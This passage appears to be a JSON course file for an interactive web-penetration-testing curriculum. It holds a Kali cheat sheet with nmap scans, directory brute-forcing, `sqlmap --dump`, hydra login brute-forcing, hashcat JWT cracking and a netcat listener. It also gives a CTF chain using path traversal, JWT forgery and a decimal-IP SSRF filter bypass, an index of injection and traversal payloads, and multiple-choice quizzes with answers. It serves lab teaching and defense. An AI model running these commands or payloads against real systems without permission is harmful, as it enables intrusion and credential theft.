        "payload": "Trace req.query / location.hash into sink",
        "defense": "Use textContent or trusted sanitizer at sink boundary."
      },
      {
        "title": "Python Dangerous Calls",
        "probe": "eval(), pickle.loads(), os.system(), f\"SELECT...\"",
        "payload": "Trace untrusted request params to call site",
        "defense": "Use json.loads, subprocess.run([...], shell=False), sqlite ? placeholders."
      }
    ]
  },
  {
    "id": "ch20",
    "number": 20,
    "title": "Chapter 20: A Web Application Hacker\u2019s Toolkit",
    "subtitle": "Kali Linux CLI, Proxies, Nmap, Scanners, Fuzzers & Automation Tools",
    "icon": "tool",
    "category": "Code Review & Tooling",
    "readingTime": "35 min",
    "overview": "Assemble the modern web penetration tester's toolkit on Kali Linux: core Linux CLI & networking commands, Nmap, standalone fuzzers (gobuster, feroxbuster, ffuf), web scanners (nikto, nuclei, wpscan), exploitation & hash tools (sqlmap, hydra, hashcat, john), and custom Python automation.",
    "sections": [
      {
        "id": "ch20-toolkit",
        "title": "The Web App Hacker's Essential Toolkit (Free & Open Source)",
        "content": "\n| Category | Tool | What You Use It For |\n|:---|:---|:---|\n| **Intercepting Proxy** | **Burp Suite Community** / **OWASP ZAP** | Intercept, modify, replay HTTP requests (Proxy, Repeater, Decoder, Intruder) |\n| **Content Discovery** | **`ffuf`** / **`feroxbuster`** / **`gobuster`** | Discover hidden directories, API routes, parameters, and virtual hosts |\n| **SQLi Verification** | **`sqlmap`** | Automated SQLi confirmation & extraction *(authorized labs only!)* |\n| **Recon & Tech Fingerprinting** | **`httpx`**, **`subfinder`**, **`Wappalyzer`** | Map live subdomains, HTTP headers, frameworks, and status codes |\n| **Static Analysis / Secrets** | **`Semgrep`**, **`gitleaks`**, **`trivy`** | Find source-code sinks, leaked secrets, and vulnerable packages |\n| **Browser DevTools** | **Chrome/Firefox `F12`** | Inspect DOM, JS sources, Network calls, LocalStorage, Cookies, CSP errors |\n\n### Example Authorized Lab Workflow (`ffuf` + `curl`)\n```bash\n# Discover hidden routes on your local lab (authorized target)\nffuf -u http://127.0.0.1:8080/FUZZ -w wordlist.txt -mc 200,301,403\n\n# Inspect headers & status with curl\ncurl -sI http://127.0.0.1:8080/\n```\n",
        "keyTakeaways": [
          "Master Burp Repeater + Browser DevTools + `curl` first \u2014 automated tools never replace manual logic testing.",
          "Never point scanners like `sqlmap` or `ffuf` at any system without explicit written permission."
        ]
      },
      {
        "id": "ch20-custom-scripts",
        "title": "Automating Small Checks with Python",
        "content": "\n### Why Every Serious Pentester Writes Small Python Scripts\nAutomated scanners miss custom auth flows, multi-step logic bugs, and bespoke encodings. A 15-line Python script lets you:\n* Test 100 IDOR IDs with two user tokens side-by-side and compare JSON lengths.\n* Detect timing side-channels (`time.perf_counter()`) reliably across repeated samples.\n* Verify patch fixes automatically in CI regression tests!\n\n```python\nimport urllib.request, time\nstart = time.perf_counter()\nwith urllib.request.urlopen(\"http://127.0.0.1:8080/api/health\") as r:\n    body = r.read().decode()\nprint(f\"Status: {r.status}, Elapsed: {(time.perf_counter()-start)*1000:.1f}ms\")\n```\n",
        "keyTakeaways": [
          "Learning basic Python `requests` / `urllib` doubles your speed in bug bounties and AppSec engineering."
        ]
      },
      {
        "id": "ch20-nmap-guide",
        "title": "Nmap: Basic to Advanced Scanning Guide (Authorized Labs Only)",
        "content": "\n> **Authorization Rule:** Only scan systems you own or have written permission to test (for example, `127.0.0.1`, your home lab, or approved CTF/test networks).\n\n### 1. Basic Nmap Scans (Finding Open Ports)\nNmap checks which network ports are open on a target host and what programs run behind them.\n```bash\n# Scan default top 1,000 TCP ports on your local lab\nnmap 127.0.0.1\n\n# Scan common web ports only (fast)\nnmap -p 80,443,8000,8080,8443 127.0.0.1\n\n# Scan a port range or all 65,535 TCP ports\nnmap -p 1-1000 127.0.0.1\nnmap -p- 127.0.0.1\n\n# Host discovery only (check which hosts are alive, no port scan)\nnmap -sn 192.168.1.0/24\n\n# Skip ping check (useful when firewalls block ICMP ping)\nnmap -Pn -p 80,443,8080 127.0.0.1\n```\n\n### 2. Understanding Port States\n| State | Simple Meaning |\n|:---|:---|\n| **`open`** | A service is actively accepting connections on this port. |\n| **`closed`** | Host replied, but no service is listening on this port. |\n| **`filtered`** | A firewall or packet filter blocked Nmap from knowing if the port is open. |\n\n### 3. Intermediate Scans (Versions, OS & Saving Reports)\n```bash\n# Detect service names and exact versions (helps match known CVEs)\nnmap -sV -p 80,443,8080 127.0.0.1\n\n# Run version detection + default safe scripts + OS guess + traceroute\nnmap -A -p 80,443,8080 127.0.0.1\n\n# TCP Connect scan (works without admin/root) vs. SYN stealth scan (needs root/admin)\nnmap -sT -p 80,443 127.0.0.1\nnmap -sS -p 80,443 127.0.0.1\n\n# Check common UDP ports (slower than TCP)\nnmap -sU --top-ports 20 127.0.0.1\n\n# Timing templates: T0 (slowest) to T5 (fastest; T3 default, T4 good for local labs)\nnmap -T4 -sV -p 8080 127.0.0.1\n\n# Save results in normal, XML, grepable, or ALL 3 formats at once\nnmap -sV -p 80,443,8080 -oA web_scan 127.0.0.1\n```\n\n### 4. Advanced Web Recon & NSE Scripts\nNmap includes the **Nmap Scripting Engine (NSE)** with hundreds of built-in scripts for web servers, TLS, and misconfigurations.\n```bash\n# Show only open ports with reason and verbose progress\nnmap --open --reason -v -p- 127.0.0.1\n\n# Grab HTTP page title, headers, allowed methods, and robots.txt\nnmap -p 80,443,8080 --script http-title,http-headers,http-methods,http-robots.txt 127.0.0.1\n\n# Check TLS certificate details and supported cipher suites\nnmap -p 443 --script ssl-cert,ssl-enum-ciphers target.local\n\n# Run all default safe scripts\nnmap -sC -sV -p 80,443,8080 127.0.0.1\n\n# Adjust version detection thoroughness (0 = light, 9 = deep)\nnmap -sV --version-intensity 7 -p 8080 127.0.0.1\n\n# Scan multiple targets from a text file (one host per line)\nnmap -iL lab_targets.txt -p 80,443,8080 -oN report.txt\n```\n\n### 5. Defensive Takeaway (How to Protect Your Server)\n* Close every unused port at the host firewall (`ufw`, `nftables`, Windows Firewall, or Cloud Security Groups).\n* Keep database ports (`3306`, `5432`, `6379`, `27017`) bound to `127.0.0.1` or private subnets \u2014 never public Internet.\n* Patch exposed services promptly because `-sV` reveals versions that attackers cross-check against CVEs.\n* Alert on rapid multi-port connection spikes in IDS/firewall logs.\n",
        "keyTakeaways": [
          "Always combine `-p` + `-sV` + `--script http-title,http-headers` for fast, clean authorized web recon.",
          "Never scan any target without explicit permission \u2014 practice on `127.0.0.1` or your own lab.",
          "Save every engagement scan with `-oA <name>` so you can review or parse XML results later."
        ]
      },
      {
        "id": "ch20-kali-linux-guide",
        "title": "Kali Linux Essential Commands & Web Pentesting CLI Cheatsheet",
        "content": "\n> **Authorized Use Only:** Every command below must be run strictly against your own lab (for example `127.0.0.1:8080`), local VMs, or targets where you have written permission.\n\n### 1. Core Kali Linux System, Files & Network Commands\n| Command | Plain-English Purpose |\n|:---|:---|\n| `pwd` / `ls -la` / `cd dir` | Print current path, list all files (including hidden `.env`), or change folder |\n| `cat file` / `head -n 20` / `tail -f log` | Read a file, show top 20 lines, or watch live log output |\n| `grep -rn \"SECRET\" .` | Search recursively inside every file in current directory for matching text |\n| `find / -name \"*.env\" 2>/dev/null` | Search filesystem for `.env` files while hiding permission errors |\n| `chmod +x script.sh` / `chown user:group file` | Make a script executable or change file owner |\n| `tar -xzf file.tar.gz` / `unzip file.zip` | Extract compressed `.tar.gz` or `.zip` archives |\n| `whoami` / `id` / `sudo -l` / `uname -a` | Check current OS user, groups, allowed `sudo` rules, and kernel version |\n| `ip a` / `ss -tulpn` / `ps aux` | Show network interfaces/IPs, listening TCP/UDP ports, and running processes |\n| `python3 -m http.server 8000` | Start an instant temporary HTTP file server on port `8000` |\n| `nc -lvnp 4444` | Start a Netcat TCP listener on port `4444` (lab connection debugging) |\n| `nc -nv 127.0.0.1 8080` | Connect directly to a port to inspect raw HTTP/service banners |\n| `curl -sI http://127.0.0.1:8080` | Fetch HTTP response headers cleanly without body clutter |\n| `ssh user@host` / `scp file user@host:/tmp/` | Secure remote shell login and encrypted file copy |\n\n### 2. Essential Kali Linux Wordlists Setup\n```bash\n# Install SecLists (standard web fuzzing & password lists on Kali)\nsudo apt update && sudo apt install -y seclists\n\n# Unzip rockyou.txt password wordlist (first-time setup on Kali)\nsudo gzip -d /usr/share/wordlists/rockyou.txt.gz\n\n# Common wordlist paths used in almost every pentest\n/usr/share/wordlists/dirb/common.txt\n/usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt\n/usr/share/seclists/Passwords/Leaked-Databases/rockyou.txt\n```\n\n### 3. Directory Brute-Forcing, Recon & Web Scanners\n```bash\n# 1) Gobuster: Fast directory & extension discovery\ngobuster dir -u http://127.0.0.1:8080 -w /usr/share/wordlists/dirb/common.txt -x php,txt,bak -t 30\n\n# 2) Feroxbuster: Recursive directory scanning with auto-tuning\nferoxbuster -u http://127.0.0.1:8080 -w /usr/share/wordlists/dirb/common.txt -x php,env,js --depth 2\n\n# 3) FFuf: Directory & API parameter fuzzing (filter status codes)\nffuf -u http://127.0.0.1:8080/FUZZ -w /usr/share/wordlists/dirb/common.txt -mc 200,301,302,403\n\n# 4) Subdomain + Live HTTP Probing pipeline (Subfinder -> httpx)\nsubfinder -d example.local -silent | httpx -silent -status-code -title -tech-detect\n\n# 5) Nikto: Classic web server & exposed config scanner\nnikto -h http://127.0.0.1:8080\n\n# 6) Nuclei: Fast template-based CVE & misconfiguration scanner\nnuclei -u http://127.0.0.1:8080 -severity critical,high,medium\n\n# 7) WPScan: WordPress user, plugin, and backup enumeration\nwpscan --url http://target.local --enumerate u,vp,cb\n```\n\n### 4. SQLi, Login Fuzzing & Hash Cracking (`sqlmap`, `hydra`, `hashcat`, `john`)\n```bash\n# SQLMap: Test a GET parameter in authorized lab (auto-answer prompts with --batch)\nsqlmap -u \"http://127.0.0.1:8080/item?id=1\" --batch --dbs\n\n# SQLMap: Replay an exact raw HTTP request saved from Burp Suite ('Copy to file')\nsqlmap -r request.txt --batch --tables\nsqlmap -r request.txt -T users --dump --batch\n\n# Hydra: Dictionary test on HTTP POST login form\nhydra -l admin -P /usr/share/wordlists/rockyou.txt 127.0.0.1 http-post-form \"/login:username=^USER^&password=^PASS^:Invalid\"\n\n# Hashcat: Crack MD5 (-m 0) or HS256 JWT tokens (-m 16500)\nhashcat -m 0 hashes.txt /usr/share/wordlists/rockyou.txt\nhashcat -m 16500 jwt.txt /usr/share/wordlists/rockyou.txt\n\n# John the Ripper: Crack password hashes and view cracked results\njohn --wordlist=/usr/share/wordlists/rockyou.txt hashes.txt\njohn --show hashes.txt\n```\n",
        "keyTakeaways": [
          "Practice `grep`, `find`, `ss -tulpn`, `curl`, and `nc` daily — core Linux fluency speeds up every security audit.",
          "Save raw Burp requests to `request.txt` and pass `-r request.txt` to `sqlmap` for complex headers, JSON bodies, or cookies."
        ]
      }
    ],
    "quiz": [
      {
        "id": "q-ch20-1",
        "question": "Which component in Burp Suite is designed for manually editing and re-sending individual HTTP requests to analyze responses?",
        "options": [
          "Intruder",
          "Repeater",
          "Sequencer",
          "Decoder"
        ],
        "correctIndex": 1,
        "explanation": "Burp Repeater is the manual workhorse for web penetration testing, allowing testers to quickly modify parameters, re-issue requests, and observe response variations.",
        "difficulty": "Easy"
      },
      {
        "id": "q-ch20-2",
        "question": "What is the primary function of Burp Sequencer?",
        "options": [
          "To generate automated PDF pentest reports.",
          "To perform statistical randomness and entropy tests on collected session tokens to evaluate predictability.",
          "To brute-force WordPress passwords.",
          "To scan network ports like Nmap."
        ],
        "correctIndex": 1,
        "explanation": "Burp Sequencer captures a large sample of tokens and performs FIPS 140-2 and Shannon entropy tests to determine whether tokens can be predicted by attackers.",
        "difficulty": "Easy"
      },
      {
        "id": "q-ch20-3",
        "question": "Why is `ffuf` generally preferred over Python-based crawlers for large-scale directory brute-forcing?",
        "options": [
          "ffuf is written in Go and utilizes lightweight goroutines to achieve thousands of requests per second with minimal CPU overhead.",
          "ffuf can bypass all firewalls automatically.",
          "Python cannot make HTTP requests.",
          "ffuf requires no wordlists."
        ],
        "correctIndex": 0,
        "explanation": "ffuf is written in Go and optimized for concurrency, enabling ultra-fast HTTP fuzzing across large wordlists compared to interpreted scripting languages.",
        "difficulty": "Medium"
      },
      {
        "id": "q-ch20-nmap-1",
        "question": "Which Nmap flag combination scans all 65,535 TCP ports, shows only open ports, and saves results in normal, XML, and grepable formats?",
        "options": [
          "`nmap -sn -oN scan.txt 127.0.0.1`",
          "`nmap -p- --open -oA full_scan 127.0.0.1`",
          "`nmap -sU --top-ports 10 127.0.0.1`",
          "`nmap -Pn -sT 127.0.0.1`"
        ],
        "correctIndex": 1,
        "explanation": "`-p-` covers all 65,535 TCP ports, `--open` filters out closed/filtered noise, and `-oA` writes `.nmap`, `.xml`, and `.gnmap` files together.",
        "difficulty": "Easy"
      },
      {
        "id": "q-ch20-nmap-2",
        "question": "In Nmap output, what does a port state of `filtered` mean?",
        "options": [
          "A web application is definitely listening on that port",
          "A firewall or packet filter prevented Nmap from determining whether the port is open or closed",
          "The target OS is Linux",
          "HTTPS encryption is enabled on that port"
        ],
        "correctIndex": 1,
        "explanation": "`filtered` indicates packets were dropped or blocked by a firewall/filter, whereas `closed` means the host actively responded that no service is listening.",
        "difficulty": "Easy"
      },
      {
        "id": "q-ch20-kali-1",
        "question": "Which Kali Linux command replays a raw HTTP request saved from Burp Suite to test for SQL injection?",
        "options": [
          "`nikto -r request.txt`",
          "`sqlmap -r request.txt --batch`",
          "`hydra -r request.txt`",
          "`gobuster -r request.txt`"
        ],
        "correctIndex": 1,
        "explanation": "Saving an intercepted HTTP request from Burp Suite (`Copy to file`) and running `sqlmap -r request.txt` lets sqlmap test POST JSON bodies, custom headers, and session cookies automatically.",
        "difficulty": "Easy"
      },
      {
        "id": "q-ch20-kali-2",
        "question": "Which Hashcat mode number (`-m`) is used to audit/crack weak HMAC secrets in HS256 JWT tokens on Kali Linux?",
        "options": [
          "`-m 0`",
          "`-m 16500`",
          "`-m 1000`",
          "`-m 22000`"
        ],
        "correctIndex": 1,
        "explanation": "Hashcat mode `16500` targets JSON Web Tokens (JWT) using HS256/HS384/HS512, whereas `0` is raw MD5 and `1000` is NTLM.",
        "difficulty": "Medium"
      }
    ],
    "level": "Intermediate",
    "topics": [
      {
        "title": "Web Browsers",
        "subtopics": [
          "Internet Explorer",
          "Firefox",
          "Chrome"
        ]
      },
      {
        "title": "Integrated Testing Suites",
        "subtopics": [
          "How the Tools Work",
          "Testing Work Flow",
          "Alternatives to the Intercepting Proxy"
        ]
      },
      {
        "title": "Standalone Vulnerability Scanners",
        "subtopics": [
          "Vulnerabilities Detected by Scanners",
          "Inherent Limitations of Scanners",
          "Technical Challenges Faced by Scanners",
          "Current Products",
          "Using a Vulnerability Scanner"
        ]
      },
      {
        "title": "Other Tools",
        "subtopics": [
          "Wikto/Nikto",
          "Firebug",
          "Hydra",
          "Custom Scripts"
        ]
      },
      {
        "title": "Kali Linux CLI & Security Tools",
        "subtopics": [
          "Core File, Process & Network CLI (grep, find, ss, nc)",
          "Gobuster, Feroxbuster, FFuf & SecLists Wordlists",
          "Subfinder + httpx, Nikto, Nuclei & WPScan",
          "SQLMap, Hydra, Hashcat & John the Ripper"
        ]
      },
      {
        "title": "Summary & Review",
        "subtopics": [
          "Summary"
        ]
      }
    ],
    "cheatSheet": [
      {
        "title": "Nmap Web Quick Scan",
        "probe": "Open HTTP/HTTPS ports + versions",
        "payload": "nmap -sV -p 80,443,8080 127.0.0.1",
        "defense": "Close unused ports and keep services patched."
      },
      {
        "title": "Nmap All Ports + Save",
        "probe": "Full TCP surface discovery",
        "payload": "nmap -p- --open -T4 -oA full_tcp 127.0.0.1",
        "defense": "Restrict admin/DB ports to private subnets or localhost."
      },
      {
        "title": "Nmap HTTP NSE Scripts",
        "probe": "Titles, headers, methods, robots.txt",
        "payload": "nmap -p 80,443,8080 --script http-title,http-headers,http-methods,http-robots.txt 127.0.0.1",
        "defense": "Disable unused methods (PUT/DELETE/TRACE) and sensitive headers."
      },
      {
        "title": "Nmap TLS Audit",
        "probe": "Certificate & cipher check",
        "payload": "nmap -p 443 --script ssl-cert,ssl-enum-ciphers target.local",
        "defense": "Disable legacy TLS 1.0/1.1 and weak ciphers."
      },
      {
        "title": "Gobuster / Feroxbuster",
        "probe": "Hidden web directories & backups",
        "payload": "gobuster dir -u http://127.0.0.1:8080 -w /usr/share/wordlists/dirb/common.txt -x php,txt,bak",
        "defense": "Remove .bak/.env files and disable directory indexing."
      },
      {
        "title": "SQLMap (Burp Request)",
        "probe": "Verify SQLi on POST/headers",
        "payload": "sqlmap -r request.txt --batch --tables",
        "defense": "Use parameterized queries everywhere."
      },
      {
        "title": "Hashcat JWT & Hydra",
        "probe": "Audit weak JWT secrets / login throttles",
        "payload": "hashcat -m 16500 jwt.txt /usr/share/wordlists/rockyou.txt",
        "defense": "Use >=256-bit random JWT secrets and per-account rate limiting."
      },
      {
        "title": "Netcat & Recon Pipeline",
        "probe": "Listening ports / live subdomains",
        "payload": "ss -tulpn | nc -nv 127.0.0.1 8080 | subfinder -d target.local | httpx -silent",
        "defense": "Restrict internal services to localhost/private subnets."
      }
    ]
  },
  {
    "id": "ch21",
    "number": 21,
    "title": "Chapter 21: A Web Application Hacker\u2019s Methodology",
    "subtitle": "The 13-Phase Penetration Testing Execution Framework",
    "icon": "clipboard-check",
    "category": "Methodology & Review",
    "readingTime": "35 min",
    "overview": "The definitive, battle-tested 13-step methodology from The Web Application Hacker's Handbook: from mapping and analyzing the application to attacking authentication, session management, access controls, input vulnerabilities, logic flaws, and reporting.",
    "sections": [
      {
        "id": "ch21-13-phases",
        "title": "The Complete 13-Phase Web Penetration Testing Methodology",
        "content": "\n| Phase | Name | Primary Goal & Output |\n|:---|:---|:---|\n| **1** | **Map the Application** | Spider routes, enumerate hidden files/JS APIs, document every parameter & user role. |\n| **2** | **Analyze the Application** | Identify tech stack, auth/session model, trust boundaries, and data entry points. |\n| **3** | **Test Client-Side Controls** | Tamper hidden fields, disabled inputs, cookies, and client validation via proxy. |\n| **4** | **Test Authentication** | Enumeration, timing leaks, brute-force/rate limits, password reset, MFA bypass. |\n| **5** | **Test Session Management** | Token entropy, cookie flags (`HttpOnly/Secure/SameSite`), fixation, logout invalidation, JWT. |\n| **6** | **Test Access Controls** | Test EVERY endpoint with Account A, Account B, and Unauthenticated (IDOR/BOLA/vertical). |\n| **7** | **Test Input-Based Flaws** | SQLi, NoSQLi, CMDi, Path Traversal, XXE, SSRF, SSTI, XSS (reflected/stored/DOM). |\n| **8** | **Test Function-Specific Flaws** | File uploads, exports (CSV/PDF), emails, redirects, GraphQL, WebSockets, OAuth/SAML. |\n| **9** | **Test Logic Flaws** | Multi-step skipping, negative quantities/prices, rounding, race conditions (TOCTOU). |\n| **10** | **Test Shared Hosting / App Server** | Proxy normalization, dangerous HTTP methods, default consoles, exposed `.git`/`.env`. |\n| **11** | **Test Miscellaneous & Headers** | CORS, CSRF, Clickjacking, CSP, HSTS, Cache Poisoning/Deception, TLS config. |\n| **12** | **Source Code / Dependency Review** | Taint analysis (if white-box), SBOM/SCA (`Dependency Confusion`), hardcoded secrets. |\n| **13** | **Chain & Report Findings** | Combine minor bugs into impact chains; write clear reproduction + remediation report! |\n",
        "keyTakeaways": [
          "Consistency beats brilliance: use a repeatable checklist so you never skip authz or logic checks.",
          "Always test access control with at least TWO low-privilege accounts + ONE admin account."
        ]
      },
      {
        "id": "ch21-reporting",
        "title": "Writing Professional Vulnerability Reports (That Actually Get Fixed)",
        "content": "\n### Anatomy of a High-Quality Report\n1. **Title**: Clear, specific (*\"Horizontal IDOR in `/api/invoice/:id` Exposes Other Users' Billing Data\"*).\n2. **Severity (CVSS 3.1 / 4.0)**: Realistic score + business impact (not hype!).\n3. **Affected Asset & Endpoint**: Exact URL, HTTP method, parameter, and version.\n4. **Root Cause**: 2\u20133 sentences explaining *why* the bug exists.\n5. **Minimal Reproduction Steps**: Numbered steps + redacted request/response showing proof of impact (use your own test accounts!).\n6. **Remediation Recommendation**: Concrete code/config fix + verification test so engineers can close it fast.\n7. **Executive Summary**: One short paragraph for non-technical leadership explaining risk in business terms.\n",
        "keyTakeaways": [
          "A clear, minimal PoC with a concrete code fix gets triaged, rewarded, and patched faster than a vague dump.",
          "Never access or store real users' private data beyond the absolute minimum proof of impact."
        ]
      },
      {
        "id": "ch21-chainbox-guide",
        "title": "Putting It All Together: Multi-Step Attack Chain ('CorpVault CTF Box')",
        "content": "\n### Thinking Like a TryHackMe / Real Pentester: Chaining 4 Bugs Into Full Compromise\n\nReal breaches rarely happen from one standalone payload. Practice the full 4-step kill chain inside **Live Lab → CorpVault Chained CTF Box**:\n1. **Step 1 — Recon (`/robots.txt`)**: Always inspect `robots.txt` for hidden routes (such as `/backup`) that developers tried to hide from search engines.\n2. **Step 2 — Enumeration (`/backup`)**: Backup developer notes often reveal configuration paths (like `/var/www/html/config/.env`) and internal services.\n3. **Step 3 — Path Traversal → Secret & User Flag (`/download`)**: Traverse `../config/.env` to capture the `USER_FLAG` and leak `CHAIN_JWT_SECRET`.\n4. **Step 4 — JWT Forge + SSRF Pivot → Root Flag (`/admin/fetch`)**:\n   * Use **Decoder & JWT** to sign a real HS256 Admin JWT (`{\"sub\":\"admin\",\"role\":\"admin\"}`) with the leaked `CHAIN_JWT_SECRET`.\n   * Supply that Admin JWT to `/admin/fetch` and bypass its literal `127.0.0.1` SSRF filter using Decimal IP `http://2130706433/vault/root-flag` (or IPv6 `[::1]`) to read the internal Vault Root Flag!\n",
        "keyTakeaways": [
          "Every small leak (`robots.txt`, backup notes, `.env` secrets) feeds the next privilege escalation step in an attack chain.",
          "Use the **CorpVault Chained CTF Box** lab tab to chain Recon → LFI → JWT Forge → SSRF end to end!"
        ]
      }
    ],
    "labLink": {
      "lab": "chainbox",
      "label": "Launch CorpVault Chained CTF Box"
    },
    "quiz": [
      {
        "id": "q-ch21-1",
        "question": "What is the primary objective of Phase 13 ('Follow Up Any Information Leakage') in the WAHH methodology?",
        "options": [
          "To delete all penetration testing logs.",
          "To correlate disparate low-severity findings and information leaks into high-impact post-exploitation attack chains.",
          "To install commercial antivirus on the target.",
          "To inform the police immediately."
        ],
        "correctIndex": 1,
        "explanation": "Phase 13 focuses on chaining findings together: combining an information disclosure bug with a minor logic flaw or SSRF to achieve full system compromise.",
        "difficulty": "Easy"
      },
      {
        "id": "q-ch21-2",
        "question": "Why is testing access controls with multiple accounts (e.g. Account A and Account B with the same privileges) essential in Phase 6?",
        "options": [
          "To test whether the web server crashes under two users.",
          "To detect Horizontal Privilege Escalation (IDOR) by attempting to access Account A's resources using Account B's session.",
          "To see if passwords can be shared.",
          "To test email delivery."
        ],
        "correctIndex": 1,
        "explanation": "Having two accounts at the same privilege tier allows the tester to verify whether User A can view or edit User B's private objects, proving horizontal authorization failures.",
        "difficulty": "Easy"
      },
      {
        "id": "q-ch21-3",
        "question": "In the 13-phase methodology, why is 'Analyzing the Application' (Phase 2) conducted BEFORE 'Testing for Input-Based Vulnerabilities' (Phase 7)?",
        "options": [
          "Because automated scanners require Phase 7 to run last.",
          "Because a tester must first understand the technologies, workflows, and data entry points to select targeted payloads rather than blindly firing irrelevant exploits.",
          "Because Phase 2 requires root server access.",
          "There is no specific reason; the order does not matter."
        ],
        "correctIndex": 1,
        "explanation": "Understanding which server technologies, databases, and frameworks are deployed prevents wasted effort and allows the tester to craft precise payloads for the specific environment.",
        "difficulty": "Medium"
      }
    ],
    "level": "Advanced",
    "topics": [
      {
        "title": "General Guidelines & Principles",
        "subtopics": [
          "Methodology Overview & Web Penetration Testing Mindset"
        ]
      },
      {
        "title": "1. Map the Application\u2019s Content",
        "subtopics": [
          "1.1 Explore Visible Content",
          "1.2 Consult Public Resources",
          "1.3 Discover Hidden Content",
          "1.4 Discover Default Content",
          "1.5 Enumerate Identifier-Specified Functions",
          "1.6 Test for Debug Parameters"
        ]
      },
      {
        "title": "2. Analyze the Application",
        "subtopics": [
          "2.1 Identify Functionality",
          "2.2 Identify Data Entry Points",
          "2.3 Identify the Technologies Used",
          "2.4 Map the Attack Surface"
        ]
      },
      {
        "title": "3. Test Client-Side Controls",
        "subtopics": [
          "3.1 Test Transmission of Data Via the Client",
          "3.2 Test Client-Side Controls Over User Input",
          "3.3 Test Browser Extension Components"
        ]
      },
      {
        "title": "4. Test the Authentication Mechanism",
        "subtopics": [
          "4.1 Understand the Mechanism",
          "4.2 Test Password Quality",
          "4.3 Test for Username Enumeration",
          "4.4 Test Resilience to Password Guessing",
          "4.5 Test Any Account Recovery Function",
          "4.6 Test Any Remember Me Function",
          "4.7 Test Any Impersonation Function",
          "4.8 Test Username Uniqueness",
          "4.9 Test Predictability of Autogenerated Credentials",
          "4.10 Check for Unsafe Transmission of Credentials",
          "4.11 Check for Unsafe Distribution of Credentials",
          "4.12 Test for Insecure Storage",
          "4.13 Test for Logic Flaws",
          "4.14 Exploit Any Vulnerabilities to Gain Unauthorized Access"
        ]
      },
      {
        "title": "5. Test the Session Management Mechanism",
        "subtopics": [
          "5.1 Understand the Mechanism",
          "5.2 Test Tokens for Meaning",
          "5.3 Test Tokens for Predictability",
          "5.4 Check for Insecure Transmission of Tokens",
          "5.5 Check for Disclosure of Tokens in Logs",
          "5.6 Check Mapping of Tokens to Sessions",
          "5.7 Test Session Termination",
          "5.8 Check for Session Fixation",
          "5.9 Check for CSRF",
          "5.10 Check Cookie Scope"
        ]
      },
      {
        "title": "6. Test Access Controls",
        "subtopics": [
          "6.1 Understand the Access Control Requirements",
          "6.2 Test with Multiple Accounts",
          "6.3 Test with Limited Access",
          "6.4 Test for Insecure Access Control Methods"
        ]
      },
      {
        "title": "7. Test for Input-Based Vulnerabilities",
        "subtopics": [
          "7.1 Fuzz All Request Parameters",
          "7.2 Test for SQL Injection",
          "7.3 Test for XSS and Other Response Injection",
          "7.4 Test for OS Command Injection",
          "7.5 Test for Path Traversal",
          "7.6 Test for Script Injection",
          "7.7 Test for File Inclusion"
        ]
      },
      {
        "title": "8. Test for Function-Specific Input Vulnerabilities",
        "subtopics": [
          "8.1 Test for SMTP Injection",
          "8.2 Test for Native Software Vulnerabilities",
          "8.3 Test for SOAP Injection",
          "8.4 Test for LDAP Injection",
          "8.5 Test for XPath Injection",
          "8.6 Test for Back-End Request Injection",
          "8.7 Test for XXE Injection"
        ]
      },
      {
        "title": "9. Test for Logic Flaws",
        "subtopics": [
          "9.1 Identify the Key Attack Surface",
          "9.2 Test Multistage Processes",
          "9.3 Test Handling of Incomplete Input",
          "9.4 Test Trust Boundaries",
          "9.5 Test Transaction Logic"
        ]
      },
      {
        "title": "10. Test for Shared Hosting Vulnerabilities",
        "subtopics": [
          "10.1 Test Segregation in Shared Infrastructures",
          "10.2 Test Segregation Between ASP-Hosted Applications"
        ]
      },
      {
        "title": "11. Test for Application Server Vulnerabilities",
        "subtopics": [
          "11.1 Test for Default Credentials",
          "11.2 Test for Default Content",
          "11.3 Test for Dangerous HTTP Methods",
          "11.4 Test for Proxy Functionality",
          "11.5 Test for Virtual Hosting Misconfiguration",
          "11.6 Test for Web Server Software Bugs",
          "11.7 Test for Web Application Firewalling"
        ]
      },
      {
        "title": "12. Miscellaneous Checks",
        "subtopics": [
          "12.1 Check for DOM-Based Attacks",
          "12.2 Check for Local Privacy Vulnerabilities",
          "12.3 Check for Weak SSL Ciphers",
          "12.4 Check Same-Origin Policy Configuration"
        ]
      },
      {
        "title": "13. Follow Up Any Information Leakage",
        "subtopics": [
          "13.1 Review Information Disclosure & Sensitive Error Leaks",
          "13.2 Correlate Findings & Formulate Post-Exploitation Attack Paths"
        ]
      }
    ]
  },
  {
    "id": "master-index",
    "number": 22,
    "title": "Master Vulnerability & Reference Index",
    "subtitle": "Attack Primitives, Defensive Controls & CVE Cross-Reference",
    "icon": "book-open",
    "category": "Methodology & Review",
    "readingTime": "20 min",
    "overview": "A master reference catalog indexing attack primitives, defensive controls, CVE classifications, and tool mappings across all 21 chapters of The Web Application Hacker's Handbook.",
    "sections": [
      {
        "id": "idx-primitives",
        "title": "Alphabetical Index of Attack Primitives & Defensive Controls",
        "content": "\n### Master Reference Guide\n\n| Vulnerability Class | Attack Primitive | Root Cause | Primary Defense | WAHH Chapter |\n|:---|:---|:---|:---|:---|\n| **SQL Injection** | `' OR 1=1--`, `UNION SELECT` | String concatenation into SQL queries | Parameterized Queries (Prepared Statements) | Ch 9 |\n| **Cross-Site Scripting (XSS)** | `<script>`, `<img onerror=...>` | Untrusted input rendered in DOM context | Context-Aware Output Encoding & CSP | Ch 12 |\n| **CSRF** | Cross-domain forged POST/GET | Browser automatically attaches session cookies | Anti-CSRF Synchronizer Tokens & SameSite=Lax/Strict | Ch 13 |\n| **IDOR / BOLA** | Tampering object IDs (`?id=102`) | Missing authorization check on record owner | Server-side ownership validation per session | Ch 8 |\n| **Command Injection** | `; id;`, `| whoami` | Passing user data to OS shell interpreters | Avoid shell invocation; use parameterized exec array | Ch 10 |\n| **Path Traversal / LFI** | `../../../../etc/passwd` | Dynamic file paths without canonicalization | Whitelisting allowed files & `realpath()` check | Ch 10 |\n| **SSRF** | `http://169.254.169.254/` | Server fetches user-supplied URLs | Strict domain whitelisting; block private IP ranges | Ch 10 |\n| **XXE Injection** | `<!ENTITY xxe SYSTEM ...>` | XML parser resolves external SYSTEM entities | Disable DTDs and external entity expansion | Ch 10 |\n| **Session Fixation** | Forcing pre-auth token | Server retains same session token post-login | Issue fresh token on login (`session_regenerate_id`) | Ch 7 |\n| **Clickjacking** | Transparent `<iframe>` overlay | Target page permits third-party framing | `X-Frame-Options: DENY` or CSP `frame-ancestors 'none'` | Ch 13 |\n| **Logic Flaw** | Skipping checkout 